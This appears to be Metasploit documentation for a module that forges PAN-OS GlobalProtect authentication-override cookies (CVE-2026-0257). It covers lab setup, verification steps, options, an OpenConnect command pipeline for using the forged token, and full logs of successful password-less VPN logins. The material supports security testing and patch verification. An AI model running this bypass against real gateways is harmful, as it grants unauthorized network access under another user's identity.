## Vulnerable Application

This module tests the legacy GlobalProtect authentication-override cookie forgery
in CVE-2026-0257. It collects the RSA certificates presented by the HTTPS
listener, encrypts a cookie for an operator-supplied identity, and requests VPN
connection credentials. Successful authentication produces JSON loot containing
the forged cookie and the issued connection material. Gateway mode retrieves a
JNLP login token; portal mode retrieves the authenticated agent policy from
`/global-protect/getconfig.esp`. A gateway login can replace an existing VPN
registration for the same identity. The module does not create a VPN tunnel or a
command-shell session.

The [vendor advisory](https://security.paloaltonetworks.com/CVE-2026-0257)
contains the authoritative release matrix. The fixed release families are:

| PAN-OS branch | Fixed releases |
| --- | --- |
| 10.2 | 10.2.7-h34, 10.2.10-h36, 10.2.13-h21, 10.2.16-h7, 10.2.18-h6 |
| 11.1 | 11.1.4-h33, 11.1.6-h32, 11.1.7-h6, 11.1.10-h25, 11.1.13-h5, 11.1.15 |
| 11.2 | 11.2.4-h17, 11.2.7-h14, 11.2.10-h7, 11.2.12 |
| 12.1 | 12.1.4-h6, 12.1.7 |

A vulnerable software release alone is insufficient. The selected portal or
gateway must accept authentication-override cookies, the requested user must
match an applicable authentication/client configuration, and the cookie-encryption
certificate's RSA public key must be exposed in the listener's certificate chain.
A separate certificate whose public key is unavailable through the listener can
prevent this module from obtaining the required key. Updated devices can also
have temporary legacy-cookie compatibility enabled, so the module uses an active
authentication check instead of treating a version string as proof.

For a VMware lab, obtain `PA-VM-ESX-10.2.8.ova` through the vendor's authorized
software distribution. Follow the [ESXi deployment instructions][esxi].
The supplied appliance uses two vCPUs, 5632 MiB RAM, and three VmxNet3 interfaces.
Connect its management and first dataplane adapters to a lab port group. A
[bootstrap ISO][iso]
containing `config/init-cfg.txt` with `type=dhcp-client` can initialize management
networking. Also include the `content`, `license`, and `software` directories.

After boot, change the initial administrator password and confirm the installed
release with `show system info`. Configure a layer-3 dataplane interface, virtual
router, tunnel interface, local user, and local-database authentication profile.
Create an RSA CA and a server certificate signed by that CA. Attach the server
certificate to an SSL/TLS service profile. Configure a GlobalProtect portal and
gateway on the dataplane address using that profile and the local authentication
profile. In their matching agent/client settings, enable cookie generation and
acceptance, select the same CA certificate for cookie encryption/decryption, and
provide a VPN address pool. Commit the configuration. Confirm that an ordinary
login with the local user's actual password succeeds before testing the bypass.

The following CLI configuration was captured from the 10.2.8 lab. First create
`gp-ca` (an RSA CA with a private key), `gp-server` (an RSA server certificate
signed by `gp-ca`), and a local VPN user through **Device > Certificate
Management > Certificates** and **Device > Local User Database > Users**. Create
an authentication profile named `gp-local`, select **Local Database**, and add
`all` to its allow list. Replace `198.51.100.10` below with the actual DHCP
address reported by `show interface ethernet1/1`.

```text
configure
set shared ssl-tls-service-profile gp-tls certificate gp-server
set shared ssl-tls-service-profile gp-tls protocol-settings min-version tls1-2
set shared ssl-tls-service-profile gp-tls protocol-settings max-version max
set network interface ethernet ethernet1/1 layer3 dhcp-client enable yes
set network interface ethernet ethernet1/1 layer3 dhcp-client create-default-route yes
set network interface ethernet ethernet1/1 layer3 dhcp-client default-route-metric 10
set network interface tunnel units tunnel.1 ip 192.0.2.1/24
set network virtual-router gp-lab interface [ ethernet1/1 tunnel.1 ]
set network tunnel global-protect-gateway gp-tunnel local-address interface ethernet1/1
set network tunnel global-protect-gateway gp-tunnel local-address ip-address-family ipv4
set network tunnel global-protect-gateway gp-tunnel tunnel-interface tunnel.1
set network tunnel global-protect-gateway gp-tunnel ipsec enable no
set network tunnel global-protect-gateway gp-tunnel max-user 10
set zone gp-external network layer3 ethernet1/1
set zone gp-vpn network layer3 tunnel.1
set global-protect global-protect-gateway gp-gateway local-address interface ethernet1/1
set global-protect global-protect-gateway gp-gateway local-address ip-address-family ipv4
set global-protect global-protect-gateway gp-gateway client-auth local-users os Any
set global-protect global-protect-gateway gp-gateway client-auth local-users authentication-profile gp-local
set global-protect global-protect-gateway gp-gateway ssl-tls-service-profile gp-tls
set global-protect global-protect-gateway gp-gateway tunnel-mode yes
set global-protect global-protect-gateway gp-gateway remote-user-tunnel tunnel.1
set global-protect global-protect-gateway gp-gateway remote-user-tunnel-configs gp-users source-user any
set global-protect global-protect-gateway gp-gateway remote-user-tunnel-configs gp-users os any
set global-protect global-protect-gateway gp-gateway remote-user-tunnel-configs gp-users ip-pool 192.0.2.10-192.0.2.20
set global-protect global-protect-gateway gp-gateway remote-user-tunnel-configs gp-users authentication-override generate-cookie yes
set global-protect global-protect-gateway gp-gateway remote-user-tunnel-configs gp-users authentication-override cookie-encrypt-decrypt-cert gp-ca
set global-protect global-protect-gateway gp-gateway remote-user-tunnel-configs gp-users authentication-override accept-cookie cookie-lifetime lifetime-in-hours 24
set global-protect global-protect-gateway gp-gateway remote-user-tunnel-configs gp-users split-tunneling access-route 192.0.2.0/24
set global-protect global-protect-portal gp-portal portal-config local-address interface ethernet1/1
set global-protect global-protect-portal gp-portal portal-config local-address ip-address-family ipv4
set global-protect global-protect-portal gp-portal portal-config client-auth local-users os Any
set global-protect global-protect-portal gp-portal portal-config client-auth local-users authentication-profile gp-local
set global-protect global-protect-portal gp-portal portal-config ssl-tls-service-profile gp-tls
set global-protect global-protect-portal gp-portal portal-config custom-login-page factory-default
set global-protect global-protect-portal gp-portal portal-config custom-home-page factory-default
set global-protect global-protect-portal gp-portal portal-config custom-help-page factory-default
set global-protect global-protect-portal gp-portal client-config configs gp-users source-user any
set global-protect global-protect-portal gp-portal client-config configs gp-users os any
set global-protect global-protect-portal gp-portal client-config configs gp-users gateways external list gp-gateway ip ipv4 198.51.100.10
set global-protect global-protect-portal gp-portal client-config configs gp-users gateways external list gp-gateway priority-rule Any priority 1
set global-protect global-protect-portal gp-portal client-config configs gp-users authentication-override generate-cookie yes
set global-protect global-protect-portal gp-portal client-config configs gp-users authentication-override cookie-encrypt-decrypt-cert gp-ca
set import network interface [ ethernet1/1 tunnel.1 ]
set global-protect global-protect-portal gp-portal client-config configs gp-users authentication-override accept-cookie cookie-lifetime lifetime-in-hours 24
commit
exit
```

Use `openssl s_client -connect <dataplane-ip>:443 -showcerts` to confirm that
both the server certificate and `gp-ca` are sent to unauthenticated clients.
With a recent OpenSSL client, the 10.2.8 listener can require
`-legacy_server_connect`. Metasploit's existing OpenSSL configuration supports
this legacy listener.

The public research and original proof of concept are available in
[Stephen Fewer's repository](https://github.com/sfewer-r7/CVE-2026-0257).

## Verification Steps

1. Configure the lab appliance as described above.
1. Start `msfconsole`.
1. Run `use auxiliary/admin/http/panos_globalprotect_cookie_forge`.
1. Run `set RHOSTS <GlobalProtect dataplane address>`.
1. Run `set USERNAME <permitted VPN username>`.
1. Run `set CONTEXT both` if the listener has both a portal and a gateway.
1. Run `check`. A successful bypass reports `Vulnerable` and identifies the
   requested user and successful context. The check performs authentication
   attempts and can create authentication-log entries or affect lockout counters.
1. Run `run verbose=true`. The module reports each successful context and saves
   JSON loot containing the verified forged cookie, issued bearer token, and
   connection parameters. These service-specific cookies are kept out of the
   password credential pool. The module does not establish a VPN tunnel.
1. Repeat `run verbose=true` to verify another execution can obtain credentials.
1. On a genuine fixed release with legacy cookies disabled, repeat the same
   checks. Failed candidates must not produce a `Vulnerable` result. A rejected
   cookie alone cannot distinguish a patch from a disabled feature, an unavailable
   certificate, or an identity that is not allowed.

## Connecting with OpenConnect

The gateway loot's `connection` object contains the fields needed by
[OpenConnect's GlobalProtect client](https://www.infradead.org/openconnect/globalprotect.html).
Use the gateway JSON, rather than the portal-policy JSON. The `computer` value
must match the name used during login. For a reproducible test, set
`ComputerName` to `lab-client` before running the module, then use:

```bash
python3 - /path/to/gateway.json <<'PY' | sudo openconnect \
  --protocol=gp --usergroup=gateway --cookie-on-stdin \
  --os=win --local-hostname=lab-client --no-dtls \
  --servercert='pin-sha256:<gateway-public-key-pin>' \
  https://<gateway-address>
import json
import sys
from urllib.parse import urlencode

with open(sys.argv[1], encoding='utf-8') as source:
    connection = json.load(source)['connection']
print(urlencode({key: connection[key] for key in
                 ('authcookie', 'portal', 'user', 'domain', 'computer')}))
PY
```

Replace the address and certificate pin with the intended gateway's values.
The pin identifies the HTTPS server's public key, which can differ from the CA
key used to forge the cookie. `--no-dtls` selects the HTTPS tunnel tested in the
lab. Match `--os` to `ClientOS` when using another client platform. OpenConnect
handles the tunnel and network configuration; the Metasploit module only
obtains the connection material. See the
[OpenConnect manual](https://www.infradead.org/openconnect/manual.html) for
certificate pins, client options, and userspace tunnel operation.

## Options

### USERNAME

A user identity accepted by the GlobalProtect configuration. This is a VPN user,
which need not be a PAN-OS administrator. No password is required. There is no
default username.

### CONTEXT

Choose `gateway`, `portal`, or `both`. The default is `gateway`. Each context gets
an empty-cookie control and then a forged-cookie attempt for each exposed RSA key,
stopping at the first accepted key for that context. `gateway` uses
`/ssl-vpn/login.esp`; `portal` uses `/global-protect/getconfig.esp`. These settings
are independent on the target.

### CookieDomain

The authentication domain serialized inside the cookie. Its default is empty.
This is independent of HttpClient's `DOMAIN` option.

### ClientOS

The client operating system sent in both the cookie and the login form. The
default is `Windows`; `Mac` and `Linux` are also available. Match the target's
client-authentication and agent configuration.

### ComputerName

The client computer name used for authentication. When unset, the module
generates a name and reuses it for that module instance. The name is included
in the connection loot because PAN-OS requires it to match when a VPN client
uses the issued gateway token. An empty or changed name can cause a subsequent
HIP check to fail.

### HostID

The client host identifier serialized in the cookie and sent in the login form.
The default is empty.

### ClientIP

The source address serialized inside the cookie. The default is `0.0.0.0`.
A gateway that restricts cookie use by original source address may require the
actual address it observes for the client.

## Scenarios

### PAN-OS 10.2.8 on VMware ESXi

Retested on December 17, 2026, with the portal and gateway configuration
shown above and an active PostgreSQL 14 database. The target address and VPN
username are sanitized. The module used `CONTEXT both` and
`ComputerName msf-panos-0257`. An explicit `check` was followed by two
`run verbose=true` executions.

```text
[*] Connected to msftest. Connection type: postgresql.
[*] Added workspace: panos0257_20261217T182010
[*] Workspace: panos0257_20261217T182010
RHOSTS => 192.0.2.10
USERNAME => labuser
CONTEXT => both
ComputerName => msf-panos-0257
[+] 192.0.2.10:443 - The target is vulnerable. GlobalProtect accepted a forged cookie for labuser (gateway, portal)
[*] Running module against 192.0.2.10
[*] Running automatic check ("set AutoCheck false" to disable)
[*] Trying gateway with certificate SHA-256 a3c9083954f84edad2aa0734e44fa63e4f0d1f02d03e388ec09eb500cf8a98f1
[*] The gateway did not issue authenticated connection material (HTTP 512)
[*] Trying gateway with certificate SHA-256 58a1b0481245c68743cd1c74178dd1aaaa5286ff37dac8c42e5bd32ca828e893
[*] Trying portal with certificate SHA-256 a3c9083954f84edad2aa0734e44fa63e4f0d1f02d03e388ec09eb500cf8a98f1
[*] The portal did not issue authenticated connection material (HTTP 512)
[*] Trying portal with certificate SHA-256 58a1b0481245c68743cd1c74178dd1aaaa5286ff37dac8c42e5bd32ca828e893
[+] The target is vulnerable. GlobalProtect accepted a forged cookie for labuser (gateway, portal)
[+] Gateway accepted the forged cookie for labuser
[+] Connection material saved to /tmp/panos-0257-retest/msf/loot/20261217122027_panos0257_202612_192.0.2.10_panos.globalprot_928478.json
[+] Portal accepted the forged cookie for labuser
[+] Connection material saved to /tmp/panos-0257-retest/msf/loot/20261217122027_panos0257_202612_192.0.2.10_panos.globalprot_155078.json
[*] Auxiliary module execution completed
[*] Running module against 192.0.2.10
[*] Running automatic check ("set AutoCheck false" to disable)
[*] Trying gateway with certificate SHA-256 a3c9083954f84edad2aa0734e44fa63e4f0d1f02d03e388ec09eb500cf8a98f1
[*] The gateway did not issue authenticated connection material (HTTP 512)
[*] Trying gateway with certificate SHA-256 58a1b0481245c68743cd1c74178dd1aaaa5286ff37dac8c42e5bd32ca828e893
[*] Trying portal with certificate SHA-256 a3c9083954f84edad2aa0734e44fa63e4f0d1f02d03e388ec09eb500cf8a98f1
[*] The portal did not issue authenticated connection material (HTTP 512)
[*] Trying portal with certificate SHA-256 58a1b0481245c68743cd1c74178dd1aaaa5286ff37dac8c42e5bd32ca828e893
[+] The target is vulnerable. GlobalProtect accepted a forged cookie for labuser (gateway, portal)
[+] Gateway accepted the forged cookie for labuser
[+] Connection material saved to /tmp/panos-0257-retest/msf/loot/20261217122027_panos0257_202612_192.0.2.10_panos.globalprot_562882.json
[+] Portal accepted the forged cookie for labuser
[+] Connection material saved to /tmp/panos-0257-retest/msf/loot/20261217122027_panos0257_202612_192.0.2.10_panos.globalprot_736609.json
[*] Auxiliary module execution completed
```

The database query after both runs confirmed that the service, vulnerability,
and four loot files were recorded without adding password credentials:

```text
Database counts: {"credentials": 0, "services": 1, "vulnerabilities": 1, "loot": 4}
```

OpenConnect 9.12-3.3 then used the second run's issued gateway token and the
matching computer name. The client pinned the lab server's public key and used
its userspace tunnel mode, leaving the host's routes unchanged. This is the
full OpenConnect output:

```text
POST https://192.0.2.10/ssl-vpn/getconfig.esp
Attempting to connect to server 192.0.2.10:443
Connected to 192.0.2.10:443
SSL negotiation with 192.0.2.10
Server certificate verify failed: signer not found
Connected to HTTPS on 192.0.2.10 with ciphersuite (TLS1.2)-(ECDHE-SECP256R1)-(RSA-SHA256)-(AES-256-GCM)
Got HTTP response: HTTP/1.1 200 OK
Date: Thu, 17 Dec 2026 18:20:54 GMT
Content-Type: application/xml; charset=UTF-8
Content-Length: 997
Connection: keep-alive
Cache-Control: no-store, no-cache, must-revalidate, post-check=0, pre-check=0
X-Frame-Options: DENY
Strict-Transport-Security: max-age=31536000;
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline'; img-src * data:; style-src 'self' 'unsafe-inline';
HTTP body length:  (997)
Tunnel timeout (rekey interval) is 180 minutes.
Idle timeout is 180 minutes.
Unknown GlobalProtect config tag <panos-version>: 10.2.8
TCP_INFO rcv mss 1460, snd mss 1460, adv mss 1460, pmtu 1500
No MTU received. Calculated 1455 for SSL tunnel. ESP disabled
POST https://192.0.2.10/ssl-vpn/hipreportcheck.esp
Got HTTP response: HTTP/1.1 200 OK
Date: Thu, 17 Dec 2026 18:20:54 GMT
Content-Type: application/xml; charset=UTF-8
Content-Length: 124
Connection: keep-alive
Cache-Control: no-store, no-cache, must-revalidate, post-check=0, pre-check=0
X-Frame-Options: DENY
Strict-Transport-Security: max-age=31536000;
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline'; img-src * data:; style-src 'self' 'unsafe-inline';
HTTP body length:  (124)
Gateway says no HIP report submission is needed.
Connecting to HTTPS tunnel endpoint ...
Configured as 192.0.2.15, with SSL connected and ESP disabled
Session authentication will expire at Sun Dec 14 12:20:28 2036

Failed to open /dev/vhost-net: No such file or directory
POST https://192.0.2.10/ssl-vpn/logout.esp
SSL negotiation with 192.0.2.10
Server certificate verify failed: signer not found
Connected to HTTPS on 192.0.2.10 with ciphersuite (TLS1.2)-(ECDHE-SECP256R1)-(RSA-SHA256)-(AES-256-GCM)
Got HTTP response: HTTP/1.1 200 OK
Date: Thu, 17 Dec 2026 18:20:58 GMT
Content-Type: application/xml; charset=UTF-8
Content-Length: 163
Connection: keep-alive
Cache-Control: no-store, no-cache, must-revalidate, post-check=0, pre-check=0
X-Frame-Options: DENY
Strict-Transport-Security: max-age=31536000;
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline'; img-src * data:; style-src 'self' 'unsafe-inline';
HTTP body length:  (163)
Logout successful.
User cancelled (SIGINT/SIGTERM); exiting.
```

The PAN-OS management API independently showed the matching user and computer
with tunnel type `SSL` and virtual address `192.0.2.15`. OpenConnect exited with
status 0 after logout, and a subsequent appliance query found zero matching SSL
tunnels. A single ICMP probe to the appliance's tunnel address `192.0.2.1`
received no reply. Access to other internal hosts was not tested.

Earlier tests also established tunnels using the forged authentication-override
cookie and a gateway token with an automatically generated computer name.

### Oversized cookie fields

On the same appliance, setting `HostID` to 300 ASCII `a` characters made the
cookie too large for both presented 2048-bit RSA keys. The module skipped both
certificates, returned `Unsupported` from `check`, and reported `BadConfig` from
a direct run with AutoCheck disabled. It did not save connection material.

```text
[*] Trying gateway with certificate SHA-256 a3c9083954f84edad2aa0734e44fa63e4f0d1f02d03e388ec09eb500cf8a98f1
[*] Skipping gateway certificate SHA-256 a3c9083954f84edad2aa0734e44fa63e4f0d1f02d03e388ec09eb500cf8a98f1: Cookie plaintext is 336 bytes; this RSA key permits 245
[*] Trying gateway with certificate SHA-256 58a1b0481245c68743cd1c74178dd1aaaa5286ff37dac8c42e5bd32ca828e893
[*] Skipping gateway certificate SHA-256 58a1b0481245c68743cd1c74178dd1aaaa5286ff37dac8c42e5bd32ca828e893: Cookie plaintext is 336 bytes; this RSA key permits 245
[*] 192.0.2.10:443 - This module does not support check. GlobalProtect gateway cookie construction failed: Cookie plaintext is 336 bytes; this RSA key permits 245
AutoCheck => false
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[*] Trying gateway with certificate SHA-256 a3c9083954f84edad2aa0734e44fa63e4f0d1f02d03e388ec09eb500cf8a98f1
[*] Skipping gateway certificate SHA-256 a3c9083954f84edad2aa0734e44fa63e4f0d1f02d03e388ec09eb500cf8a98f1: Cookie plaintext is 336 bytes; this RSA key permits 245
[*] Trying gateway with certificate SHA-256 58a1b0481245c68743cd1c74178dd1aaaa5286ff37dac8c42e5bd32ca828e893
[*] Skipping gateway certificate SHA-256 58a1b0481245c68743cd1c74178dd1aaaa5286ff37dac8c42e5bd32ca828e893: Cookie plaintext is 336 bytes; this RSA key permits 245
[-] Auxiliary aborted due to failure: bad-config: GlobalProtect gateway cookie construction failed: Cookie plaintext is 336 bytes; this RSA key permits 245
[*] Auxiliary module execution completed
```

[esxi]: https://docs.paloaltonetworks.com/vm-series/deployment/private-cloud/set-up-a-vm-series-firewall-on-an-esxi-server
[iso]: https://docs.paloaltonetworks.com/vm-series/getting-started/bootstrap-the-vm-series-firewall/bootstrap-the-vm-series-firewall-on-esxi
